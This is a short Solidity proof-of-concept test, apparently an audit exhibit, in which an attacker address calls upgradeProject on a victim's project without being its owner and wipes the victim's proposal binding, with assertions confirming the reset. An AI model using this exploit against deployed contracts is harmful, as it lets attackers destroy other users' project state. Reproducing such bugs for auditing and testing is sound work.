// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        // Victim creates a real project with a proposal request.
        vm.prank(VICTIM);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(projectId, "recParam", "server.url");
        require(reqId != bytes32(0), "setup req failed");

        (, bytes32 beforeProp,) = blueprint.getProjectInfo(projectId);
        assertTrue(beforeProp != bytes32(0), "setup: proposal not set");

        // Attacker (not owner) resets the victim's project via upgradeProject.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("attackerUpgradesVictimProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Harmful outcome: victim's proposal binding erased.
        (, bytes32 afterProp,) = blueprint.getProjectInfo(projectId);
        assertEq(afterProp, bytes32(0), "project proposal not reset");
    }
}
